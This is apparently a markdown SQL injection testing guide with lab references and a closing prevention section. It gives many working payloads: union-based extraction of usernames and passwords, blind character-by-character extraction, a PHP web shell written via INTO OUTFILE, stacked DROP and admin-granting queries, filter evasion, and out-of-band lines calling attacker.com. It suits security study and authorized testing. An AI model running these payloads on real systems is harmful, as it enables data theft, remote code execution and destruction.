# 💉 SQL Injection

SQL Injection (SQLi) occurs when unsanitized user input is **inserted directly into a SQL query** sent to a database.

An attacker can alter the query's logic to read, modify, or delete data, bypass authentication, or in some cases execute commands on the underlying OS.

## 🧠 1. What is SQL Injection?

Many applications build queries via string concatenation instead of parameterized queries:

- `mysqli_query()` / raw PDO concatenation (PHP)
- `cursor.execute("..." + input)` (Python)
- `Statement` (not `PreparedStatement`) (Java)
- Raw template literals in `mysql2` / `pg` (Node.js)

If user input is not properly escaped, parameterized, or validated, an attacker can inject SQL syntax that changes the query's meaning.

> **Note on ORMs:** A properly used ORM method call like `Film::getById(2)` is generally safe because the ID is bound as a parameter under the hood, not string-concatenated. Risk returns the moment someone drops to a raw/`whereRaw`-style query and concatenates input back in.

## 📥 2. Vulnerable Code Example & Mechanics

### PHP Example

```php
$id = $_GET['id'];
$query = "SELECT * FROM users WHERE id = '" . $id . "'";
$result = mysqli_query($conn, $query);
```

If the input provided is: `' OR '1'='1`

The underlying query becomes: `SELECT * FROM users WHERE id = '' OR '1'='1'`

→ returns all rows instead of one.

## 🗂️ 3. Types of SQL Injection

- **In-band (Classic):**
  - **Error-based** — Database error messages leak query structure or data. Two common sub-techniques:
    - **Double query (duplicate-key error)** — forces a `GROUP BY`/`COUNT(*)` duplicate-entry error that embeds data in the error text.
    - **XPath-based** — abuses `EXTRACTVALUE()` / `UPDATEXML()` (MySQL's built-in XPath functions), which throw an error containing the first ~32 chars of their argument.
  - **Union-based** — `UNION SELECT` appends attacker-controlled columns to the result set.
- **Blind:**
  - **Boolean-based** — Page response (content/layout) changes based on a true/false condition.
  - **Time-based** — Response is delayed using functions like `SLEEP()` / `pg_sleep()` / `WAITFOR DELAY` / `BENCHMARK()` to confirm execution.
- **Out-of-Band (OOB):** Data is exfiltrated via a side channel (DNS, HTTP) when no response or timing channel is usable (e.g. `xp_dirtree`, `UTL_HTTP`, `LOAD_FILE` with UNC paths).
- **Second-order:** Payload is stored safely in one request but executed unsafely when read/used in a later query elsewhere in the app.
- **Stacked queries:** The driver allows multiple statements separated by `;` in one request (`SQL1;SQL2;SQL3`), so a `SELECT`-only injection point can be turned into `INSERT`/`UPDATE`/`DROP`.
- **Query-type specific:**
  - **Insert injection** — the injectable value is one of the fields of an `INSERT ... VALUES (...)` statement.
  - **Update injection** — the injectable value sits inside a `SET` clause of an `UPDATE` statement.
  - **Authentication bypass** — classic login-form injection that manipulates the `WHERE`/boolean logic of the auth query itself, not a data-extraction technique.
  - **Sort/Order injection** — the injectable value is a column name passed straight into `ORDER BY`, which usually can't take a normal parameterized value, so different detection/exploitation tricks apply (see 6.8).

## 📍 4. Attack Surface & Discovery (Where to Look)

### Common Parameter Names

- **Identifiers:** `id`, `uid`, `user_id`, `pid`, `item`, `ref`
- **Search / Filter:** `q`, `search`, `query`, `keyword`, `filter`, `category`
- **Sort / Pagination:** `sort`, `order`, `orderby`, `page`, `limit`
- **Auth:** `username`, `email`, `login`, `token`
- **Misc:** HTTP headers (`User-Agent`, `X-Forwarded-For`, `Referer`), cookies, JSON body fields

### Vulnerable Application Features

- **Login / Auth forms:** Username/password fields, "remember me" tokens.
- **Search bars & filters:** Product search, advanced filters, autocomplete endpoints.
- **Reporting / Dashboards:** Date-range filters, export-to-CSV features, admin panels.
- **URL / API parameters:** REST endpoints like `/api/products?category=`, `/report?id=`.
- **Sorting features:** Column names passed to `ORDER BY` (often not parameterizable by drivers, so frequently left vulnerable).
- **Multi-tenant apps:** Parameters controlling tenant/org ID.

### Discovery Techniques

- **Parameter Fuzzing:** `ffuf`, `arjun`, Burp's parameter miner.
- **Error Analysis:** Verbose DB errors (stack traces, driver names) revealing backend type (MySQL/MSSQL/PostgreSQL/Oracle/SQLite).
- **Behavioral Diffing:** Compare responses for `id=1` vs `id=1'` vs `id=2-1` to spot anomalies.
- **Client-Side Code Analysis:** Inspect JS for API calls and hidden parameters.

## 🧩 5. Context Fingerprinting

Before crafting payloads, determine how input is placed in the query:

1. **Context type:**
   - Numeric context: `... WHERE id = 1`
   - String context: `... WHERE name = 'input'`
   - Identifier context: column/table name, `ORDER BY input`
   - LIKE clause: `... WHERE name LIKE '%input%'`
2. **Database engine fingerprint** (syntax differs per engine):
   - MySQL: `' OR SLEEP(5)-- -`, comments `-- `, `#`, `/* */`, `CONCAT()`
   - PostgreSQL: `pg_sleep(5)`, `||` for concatenation
   - MSSQL: `WAITFOR DELAY '0:0:5'`, `;--`, `xp_cmdshell` (if enabled)
   - Oracle: `DBMS_LOCK.SLEEP(5)`, no multi-statement via `;` normally
   - SQLite: limited `UNION`-based techniques, no stacked queries via most drivers
3. **Query type:** `SELECT` vs `INSERT`/`UPDATE` (blind-only, no reflected output) vs stacked queries (`;` allowed?).
4. **Quote type:** Does breaking out require `'`, `"`, or none (numeric)?

## 🧪 6. Testing Methodologies (What Tests to Run)

### 6.1 Manual Syntax Probing

Test every HTTP method and every input surface — query string, body, headers (`User-Agent`, `X-Forwarded-For`, `Referer`, `Cookie`), not just the obvious parameter.

```
id=1'
id=1"
id=1\
id=1`
id=1)
id=1))
id=1)))
id=1')))
id=1")))

id=1+and+1=1   --> loads normally
id=1+and+1=0   --> fails to load / different output

id=1 AND 1=1
id=1 AND 1=2
id=1' AND '1'='1
id=1' AND '1'='2
```

Compare responses: an error, a blank page, a partial/incomplete page load, or a content difference between the `1=1` and `1=0`/`1=2` variants all indicate injection. The number of closing parentheses needed (`)`, `))`, `)))`) depends on how deeply the original query already wraps the parameter.

### 6.2 Union-Based Testing

#### 6.2.1 Detection

In this technique the attacker can pull data out directly since the web application echoes it back. A few rules about `UNION SELECT` and `ORDER BY`:

- When using `ORDER BY`, a column **name** or column **number** can be used (if the column number doesn't exist, an error is raised).
- When using `UNION SELECT`, the number of columns (and column order) of all queries combined must be the same.
- `UNION SELECT` cannot be used after `ORDER BY`.

So vulnerability discovery can be done with `ORDER BY`:

```
Default request:
page/?id=54

Test 1:
page/?id=54  order by 1
page/?id=54' order by 1#
page/?id=54" order by 1#

Test 2:
page/?id=54  order by 1000
page/?id=54' order by 1000#
page/?id=54" order by 1000#
```

We can confirm the SQLi when:

- Default == Test 1
- Test 1 ≠ Test 2

#### 6.2.2 Exploitation

**Step 1 — find the column count.** `ORDER BY` (or `GROUP BY`, which behaves the same way for this purpose) can be used; for a large unknown table, bisect downward from a high number instead of counting up from 1, which is much faster:

```
order by 100 -> not load
order by 50  -> not load
order by 25  -> not load
order by 15  -> not load
order by 10  -> not load
order by 9   -> not load
order by 8   -> not load
order by 7   -> not load
order by 6   -> not load
order by 5   -> not load
order by 4   -> load   => column count = 4
```

Small/simple version (counting up, for a small table):

```
page/?id=54 order by 1 # same as default request
page/?id=54 order by 2 # same as default request
page/?id=54 order by 3 # same as default request
page/?id=54 order by 4 # not same as default request  -> 3 columns
```

**Step 2 — build the `UNION SELECT`**, matching the column count. If plain integers error out (type mismatch on a column expecting text/float/binary), try variations:

```
union select 1,2,3,4
union select -1,-2,-3,-4
union select 1.1,2.2,3.3,4.4
union select (1),(2),(3),(4)
union select 0x41,0x42,0x43,0x44
union select '1','2','3','4'
union select X'41',X'42',X'43',X'44'
```

**Step 3 — identify which column numbers are reflected** in the output (replace one at a time with a marker like a unique number or `user()`), then use that position for real data:

**0) Quick fingerprint of the reflected columns:**

```sql
union select 1,user(),version(),database()
```

**1) Get the database name** — `database()`, or enumerate via `information_schema.schemata`:

```sql
' union select group_concat(schema_name),2,3 from information_schema.schemata#
```

`group_concat()` merges multiple rows/columns from the subquery into a single string, so the whole list comes back in one field. When `group_concat()` isn't usable (e.g. heavily filtered), paginate manually with `LIMIT offset,1` instead, first counting rows and then walking through each one:

```sql
select count(SCHEMA_NAME) from information_schema.SCHEMATA
select SCHEMA_NAME from information_schema.SCHEMATA limit 0,1
select SCHEMA_NAME from information_schema.SCHEMATA limit 1,1
select SCHEMA_NAME from information_schema.SCHEMATA limit 2,1
-- ... up to count-1
```

> 💡 **Collation-mismatch bypass:** if `UNION` fails with an *"Illegal mix of collations"* error (common when comparing `information_schema` text columns against the app's own charset), cast the value: `convert(table_name using latin1)`.

**2) Get the table names** — `information_schema.tables`:

```sql
' union select group_concat(table_name),2,3 from information_schema.tables where table_schema='level2'#
' union select group_concat(table_name),2,3 from information_schema.tables where table_schema=database()#
```

`database()` conveniently returns the name of the database currently in use, so you don't have to hardcode it.

**3) Get the column names** — `information_schema.columns`:

```sql
' union select group_concat(column_name),2,3 from information_schema.columns where table_schema='level2' and table_name='my_secret_table'#
' union select group_concat(column_name),2,3 from information_schema.columns where table_schema=database() and table_name='my_secret_table'#
```

**4) Pull out the actual data:**

```
page/?id=54 union select column_name_1,column_name_2,3 from table_name
page/?id=54 union select username,password,3 from users
```

```sql
' union select group_concat(flag),2,3 from my_secret_table#
```

> 💡 **Tip:** If quotes are blocked by a filter, use hex encoding instead of a string literal, e.g. `0x70656F706C65` instead of `'people'` (note: hex can't replace SQL keywords like `select`, only string/identifier literals):
> ```sql
> ... where table_name = 'people'
> ... where table_name = 0x70656F706C65
> ```

**Recommended hands-on lab:** [PortSwigger – SQL injection UNION attack, retrieving data from other tables](https://portswigger.net/web-security/sql-injection/union-attacks)

#### 6.2.3 Escalating Beyond Data Extraction (MySQL, when the DB user has elevated privileges)

These steps only apply in a lab/engagement where you're authorized to test impact, and only when the connecting DB account is over-privileged (commonly `root`):

**Check current privileges:**

```sql
select user,host,authentication_string,File_priv from mysql.user
```

**Read arbitrary local files** (requires `FILE` privilege and `secure_file_priv` not restricting it):

```sql
SHOW VARIABLES LIKE 'secure_file_priv';
SELECT @@global.secure_file_priv;
-- if this is NULL, file read/write via SQL is disabled

select load_file('/etc/passwd')
select load_file(0x2f6574632f706173737764)
select hex(load_file('/etc/passwd'))
```

**Write a file to a web-accessible path** (requires `FILE` privilege, a writable `secure_file_priv` path, and the web root to be writable by the MySQL process) — this is how a SQLi can escalate to remote code execution; only attempt with explicit authorization:

```sql
union select 1,'<?php system($_GET[c]); ?>',3,4 into outfile '/var/www/html/shell.php'
select '<?php system($_GET[c]); ?>' into outfile '/var/lib/mysql-files/shell.php'
```

### 6.3 Error-Based Testing (MySQL example)

#### 6.3.1 Double Query (duplicate-key error)

Abuses the fact that `GROUP BY` on an expression containing `rand()` can trigger a *"Duplicate entry"* error that leaks the evaluated expression. `floor(rand(0)*2)` alternates `0`/`1`, which collides when grouped, and the collision error message echoes the attacker-controlled string:

```sql
union select 1,count(*),concat(':',user(),floor(rand()*2))a,4
  from information_schema.tables group by a

union select 1,count(*),
  concat(':',(select table_name from information_schema.tables where TABLE_SCHEMA = database() limit 0,1),floor(rand()*2))a,4
  from information_schema.tables group by a
```

#### 6.3.2 XPath-Based (`EXTRACTVALUE()` / `UPDATEXML()`)

Both functions expect a valid XPath expression as their second argument; feeding them an invalid one throws an error whose text includes (up to ~32 characters of) the evaluated subquery:

```
id=1 AND extractvalue(1, concat(0x7e, (SELECT version())))
id=1 AND updatexml(1, concat(0x7e, (SELECT database())), 1)
```

Since the leaked text is capped around 32 characters, longer values need `substring()`/`substr()` to walk through the rest in chunks:

```sql
SELECT extractvalue(1, concat(':', (SELECT password FROM users LIMIT 2,1)))
-- leaks only the first ~32 chars, e.g. "...34A" (truncated)

SELECT extractvalue(1, concat(':', (SELECT substring(password,32) FROM users LIMIT 2,1)))
-- leaks the remainder, starting at character 32
```

### 6.4 Blind SQL Injection — Boolean-Based

#### 6.4.1 Detection

Blind SQLi splits into two main flavors:

- **Boolean-based blind** → there's a visible result of the data (a true/false condition changes the page).
- **Time-based blind** → there's no visible data at all; only a delay confirms execution.

**Boolean-based detection:**

```
Default request:
page/?id=54

Test 1:
page/?id=54  and 1=1
page/?id=54' and '1'='1
page/?id=54" and "1"="1

Test 2:
page/?id=54  and 1=2
page/?id=54' and '1'='2
page/?id=54" and "1"="2
```

We confirm the SQLi when:

- Default request == Test 1
- Test 1 ≠ Test 2

#### 6.4.2 Exploitation

Follow the *concept*, not the exact syntax:

- Define two conditions: **true** and **false**.
- Use a conditional function like `IF()` to turn the extraction into a true/false signal.
- Data can't be extracted all at once — extract it **byte by byte**.

```
page/?id=54 and 1=1              # True condition
page/?id=54 and 1=2              # False condition
page/?id=54 and 1=IF(2>1,1,0)    # True condition
page/?id=54 and 1=IF(1>1,1,0)    # False condition
```

**Extract the database name length first:**

```
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>1,1,2)-- -  # True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>2,1,2)-- -  # True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>3,1,2)-- -  # True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>4,1,2)-- -  # True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>5,1,2)-- -  # True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>6,1,2)-- -  # False  -> length = 6
```

Once you know the length, extract the characters one position at a time with `SUBSTRING()`:

```sql
-- step 1: find true/false conditions
page/?id=54 and 1=1                                               -- True
page/?id=54 and 1=2                                               -- False
page/?id=54 and 1=IF(2>1,1,0)                                     -- True
page/?id=54 and 1=IF(1>1,1,0)                                     -- False

-- step 2: find the database name length
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>1,1,0)-- -       -- True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>2,1,0)-- -       -- True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>3,1,0)-- -       -- True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>4,1,0)-- -       -- True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>5,1,0)-- -       -- True
page/?id=54 and 1=IF((SELECT LENGTH(DATABASE()))>6,1,0)-- -       -- False -> length is 5

-- step 3: extract each character of the database name
page/?id=54 and 1=IF((SELECT substr(DATABASE(),1,1))='a',1,0)     -- False
page/?id=54 and 1=IF((SELECT substr(DATABASE(),1,1))='b',1,0)     -- False
page/?id=54 and 1=IF((SELECT substr(DATABASE(),1,1))='l',1,0)     -- True -> 1st char = 'l'

page/?id=54 and 1=IF((SELECT substr(DATABASE(),2,1))='a',1,0)     -- False
-- ... repeat for each position until all 5 characters of the database name are recovered

-- step 4: the same approach works for table names and column names too
```

**Useful MySQL functions for char-by-char extraction:**

| Function | Example | Result |
|---|---|---|
| `length()` | `select length('ali')` | `3` |
| `substring()` / `substr()` | `substring('ali',2,1)` | `l` |
| `mid()` | `mid('alireza',4,4)` | `reza` |
| `left()` | `left('alireza',3)` | `ali` |
| `right()` | `right('alireza',4)` | `reza` |
| `ascii()` | `ascii('A')` | `65` |
| `ord()` | `ord('A')` | `65` |
| `hex()` | `hex('D')` | `0x44` |

A comparison can test by literal character, by hex, or by ASCII code — whichever survives the target's filtering best:

```sql
and (select mid(database(),1,1))='a'
and (select mid(database(),1,1))=0x43
and (select ascii(mid(database(),1,1)))=65
and (select ord(mid(database(),1,1)))=65
and (select hex(mid(database(),1,1)))=0x41
```

**Discovering table/column names blindly via `COUNT()` and `LIKE`**, when you don't yet know exact names to test with `='a'`-style comparisons:

```sql
and (select count(*) from information_schema.tables where TABLE_SCHEMA=database() and table_name='users' limit 0,1)
-- 0 -> false, 1 -> true

and (select count(*) from information_schema.tables where TABLE_SCHEMA=database() and table_name like '%user%' limit 0,1)
and (select count(*) from information_schema.tables where TABLE_SCHEMA=database() and table_name like '%admin%' limit 0,1)
and (select count(*) from information_schema.tables where TABLE_SCHEMA=database() and table_name like '%token%' limit 0,1)
```

A real-world style worked example is PortSwigger's classic **"conditional responses" lab** (recommended to actually solve, not just read): https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses

<details>
<summary>Solution walkthrough</summary>

1. Visit the shop's front page and use Burp Suite to intercept/modify the request carrying the `TrackingId` cookie. Assume the original value is `TrackingId=xyz`.
2. Change the cookie to: `TrackingId=xyz' AND '1'='1` — confirm the "Welcome back" message still appears.
3. Change it to: `TrackingId=xyz' AND '1'='2` — confirm the message disappears. This proves you can test a single boolean condition and infer the result.
4. Change it to: `TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a` — a true result confirms a table called `users` exists.
5. Change it to: `TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a` — a true result confirms a user called `administrator` exists.
6. Find the password length: `TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a` — true, so the password is longer than 1 character.
7. Keep incrementing (`>2`, `>3`, ...) in Burp Repeater until the "Welcome back" message disappears — that marks the password length (20 characters in this lab).
8. To recover each character, send the request to Burp Intruder, since this needs far more requests.
9. In the Positions tab, set the cookie to: `TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a` — this extracts one character and compares it to a test value.
10. Mark only the final `a` as the payload position (select it, click "Add §"): `TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='§a§`
11. In the Payloads tab, use a "Simple list" of `a-z` and `0-9` (the lab's password is lowercase alphanumeric).
12. In Settings → "Grep - Match", clear the list and add `Welcome back` so each response is flagged automatically.
13. Start the attack.
14. The row where the "Welcome back" column is ticked shows the correct character for position 1.
15. Go back to Positions, change the offset from `1` to `2`: `TrackingId=xyz' AND (SELECT SUBSTRING(password,2,1) FROM users WHERE username='administrator')='a`
16. Re-run, note the character for position 2.
17. Repeat for every offset until the full password is recovered.
18. Log in as `administrator` with the recovered password via "My account".

**Note:** this can be made more elegant — e.g. a binary search over the character space instead of brute-forcing `a-z0-9` per position, or a single Intruder attack with two payload positions and the "Cluster bomb" attack type to cover every offset/character permutation at once.
</details>

### 6.5 Blind SQL Injection — Time-Based

**Detection** — relies on the timing difference between requests, with no data reflected at all:

```
page/?id=54  and sleep(10)
page/?id=54' and sleep(10)#
page/?id=54" and sleep(10)#
```

**Exploitation** — same concept as boolean-based blind, but instead of the true branch returning `1`, it triggers a `SLEEP()`:

```sql
page/?id=54 and 1=IF((SELECT substr(DATABASE(),1,1))='a',sleep(10),0) #
```

If the first character of the database name is `'a'`, the response is delayed ~10s; otherwise it returns immediately. Walk through every position and every candidate character exactly like the boolean-based technique, just reading the result from timing instead of from page content.

A quick sanity check that `IF()` itself works as expected before relying on it:

```sql
SELECT if((SELECT 1),'Yes','No')
SELECT if((select mid(database(),1,1)='m'),'Yes','No')
```

Where `SLEEP()` is disabled or filtered, `BENCHMARK()` is a CPU-bound alternative that produces a similar delay by repeating a cheap operation many times:

```sql
if(substr(user(),1,1)='r', sleep(1), null)
if(substr(user(),1,1)='r', BENCHMARK(10000000, rand()), null)
```

Other engine syntax:

```
id=1 AND SLEEP(5)-- -                         (MySQL)
id=1; SELECT pg_sleep(5)-- -                   (PostgreSQL, if stacked queries allowed)
id=1; WAITFOR DELAY '0:0:5'--                  (MSSQL)
id=1 AND 1=(SELECT 1 FROM (SELECT SLEEP(5))x)  (MySQL, no stacked queries needed)
```

Always compare delayed payload timing against a baseline (no payload) request, and repeat each test a couple of times to rule out normal network jitter.

### 6.5.1 Exfiltrating Blind Data via DNS / HTTP

When neither a reflected difference nor a reliable timing channel is usable, fall back to out-of-band exfiltration (see 6.6) and correlate the callback with the injected condition. Useful references:

- https://portswigger.net/web-security/sql-injection/cheat-sheet
- https://www.acunetix.com/blog/articles/blind-out-of-band-sql-injection-vulnerability-testing-added-acumonitor

### 6.6 Out-of-Band (OOB) Testing

```
# MSSQL - DNS exfil via xp_dirtree
'; EXEC master..xp_dirtree '\\attacker.com\share'--

# Oracle - HTTP/DNS exfil
SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT banner FROM v$version WHERE rownum=1)) FROM dual

# MySQL - load_file / OOB via UNC path (if FILE priv + Windows)
' UNION SELECT LOAD_FILE('\\\\attacker.com\\a')-- -
```

Use `interactsh`, `webhook.site`, or Burp Collaborator to catch the callback.

### 6.7 Automated Tools

- `sqlmap -u "<url>" --batch --dbs`
- `sqlmap --level=5 --risk=3` for deeper parameter/header testing
- `sqlmap -r request.txt` for complex requests captured from Burp

### 6.8 Authentication Bypass Injection

A different goal from data extraction: instead of reading data out, the injection manipulates the boolean logic of the login query itself so it always matches a row.

```
Classic payloads (in the username field):
admin' or 1=1 #
' or 1=1 #
```

If the backend builds something like:

```sql
SELECT * FROM users WHERE username = '$username' AND password = '$password'
```

A username of `admin' --` (or `admin'#`) comments out the password check entirely, logging in as `admin` with no valid password needed. A payload split across username/password fields works too — e.g. username `admin\` (escaping the closing quote) with password set to `or 1=1 #`, so the two concatenate into a query whose `WHERE` clause always evaluates true.

### 6.9 Sort / ORDER BY Injection

```
/users/?sort_field=id
/users/?sort_field=username
```

```sql
SELECT * FROM users ORDER BY [sort_field] asc
```

A column name plugged straight into `ORDER BY` usually can't be swapped for a normal boolean/time payload the way a `WHERE` value can, because `ORDER BY` expects a column reference, not an arbitrary expression tacked on with `AND`/`OR`. The common trick is `RAND(seed)`: passing a **constant** seed makes the row order deterministic and repeatable, so you can detect a true/false condition by whether the row order changes, and detect timing by wrapping the seed in a conditional sleep:

```sql
-- boolean: row order changes depending on whether the condition is true
rand((select mid(database(),1,1))='a')
rand((select mid(database(),1,1))='m')

-- time-based: same idea, but the condition triggers a delay instead
rand((SELECT if((select mid(database(),1,1)='a'),sleep(10),0)))
rand((SELECT if((select mid(database(),1,1)='m'),sleep(10),0)))
```

### 6.10 Insert / Update Injection

**Insert injection** — the injectable value is one of the fields written by an `INSERT`:

```sql
-- Original:
INSERT INTO film (title,year,country) VALUES ('$title','$year','$country')

-- Payload breaks out of the first value and appends extra columns/subqueries:
title = 1',2,user())#
-- resulting query:
INSERT INTO film (title,year,country) VALUES (1',2,user())#)

-- Can also be used to exfiltrate data into a field you can later read back:
title = 2',2,(select table_name from information_schema.tables where TABLE_SCHEMA = database() limit 0,1))#
```

**Update injection** — the injectable value sits inside a `SET` clause, so the trick is to redefine the same column a second time with attacker-controlled data (the last assignment to a column wins in MySQL):

```sql
-- Original:
UPDATE film SET title = '$title', year = '$year', country = '$country' WHERE id = '$id'

-- Payload:
title = ccc', title = user() -- 
-- resulting query:
UPDATE film SET title = 'ccc', title = user() WHERE id = 2 # ', year = '$year', country = '$country' WHERE id = '$id'
```

### 6.11 Stacked (Multiple) Queries

If the driver/connector allows multiple statements in one call (`SQL1;SQL2;SQL3`), an injection point that only looks like a `SELECT` can be escalated to arbitrary `INSERT`/`UPDATE`/`DROP`/DDL statements:

```sql
1';INSERT INTO users (username,password) VALUES ('attacker','x')--
1';DROP TABLE logs--
1';UPDATE users SET role='admin' WHERE username='attacker'--
```

This is driver-dependent: many common web stacks (e.g. PHP's `mysqli_query()` with a single statement, most ORM query builders) explicitly disallow stacked queries by default, while some CLI/driver configurations (and `sqlmap --dbms=mysql --level=5` style testing) do allow it — always confirm support before assuming it works.

## 🛡️ 7. Filter Evasion & Encoding Bypass

When keywords, quotes, or spaces are filtered:

- **Comment variations:** `-- -`, `#`, `/*comment*/`, inline comments to split keywords: `UN/**/ION SEL/**/ECT`
- **Case variation:** `UnIoN SeLeCt` (bypasses naive case-sensitive blacklists)
- **Whitespace alternatives:** `/**/`, tabs, newlines instead of spaces: `UNION/**/SELECT`
- **Encoding:** URL-encode payloads (`%27` for `'`, `%20`/`+` for space); double-encoding (`%2527`) against filters that decode once before checking
- **Alternative string concatenation:** `CONCAT()` (MySQL), `||` (PostgreSQL/Oracle), `+` (MSSQL)
- **Quote-less payloads:** Using hex (`0x41414141`) or `CHAR()`/`CHR()` to avoid quote characters entirely
- **Logical operator alternatives:** `OR` → `||`, `AND` → `&&` (where the dialect/driver allows)

## ✅ 8. Confirmation & Classification Matrix (How to Confirm)

| Result Type | Description | Verification Criterion |
|---|---|---|
| **In-band (Error-based)** | DB error message reflected in response | Error text reveals query/DB structure |
| **In-band (Union-based)** | Extra data appears in normal response via UNION | Attacker-chosen values appear in rendered output |
| **Blind (Boolean)** | Page content/length differs on true vs false condition | Consistent diff between `1=1` and `1=2` across repeats |
| **Blind (Time-based)** | Response delayed only when condition is true | Delay matches injected value (e.g. ~5s) above baseline, repeatable |
| **Out-of-Band** | Interaction logged on external listener | DNS/HTTP hit received correlating with payload execution |

_Note: Always capture a baseline response (no payload, and a syntactically valid but harmless payload) to rule out false positives from network jitter or app logic._

## ⚒️ 9. Analysis Tools & Payload Repositories

- **sqlmap:** Automated detection and exploitation (union, error, blind, time-based, OOB, stacked queries).
- **Burp Suite:** Repeater for manual testing, Intruder for payload fuzzing, Collaborator for OOB detection.
- **jSQL Injection / NoSQLMap:** GUI alternative / NoSQL variants.
- **OOB Listeners:** `interactsh`, `webhook.site`, custom DNS/HTTP listeners.
- **Payload Resources:** [PayloadsAllTheThings - SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)

## 🛡️ 10. Prevention & Remediation

- ✅ **Parameterized Queries / Prepared Statements:** Always bind user input as parameters, never concatenate (e.g. `cursor.execute("SELECT * FROM users WHERE id = %s", (id,))`).
- ✅ **ORM Usage:** Use a well-maintained ORM correctly (avoid raw-query escape hatches with concatenated input).
- ✅ **Input Validation & Allowlists:** Strictly validate type/format/length (e.g. numeric IDs, enum-based sort columns).
- ✅ **Least Privilege DB Accounts:** App's DB user should have only the permissions it needs (no `FILE`, no `DROP`, limited tables).
- ✅ **Escape When Unavoidable:** Use driver-specific escaping functions as a last resort, never custom regex-based escaping.
- ✅ **WAF as Defense-in-Depth:** Not a substitute for fixing the root cause, but can reduce exposure.

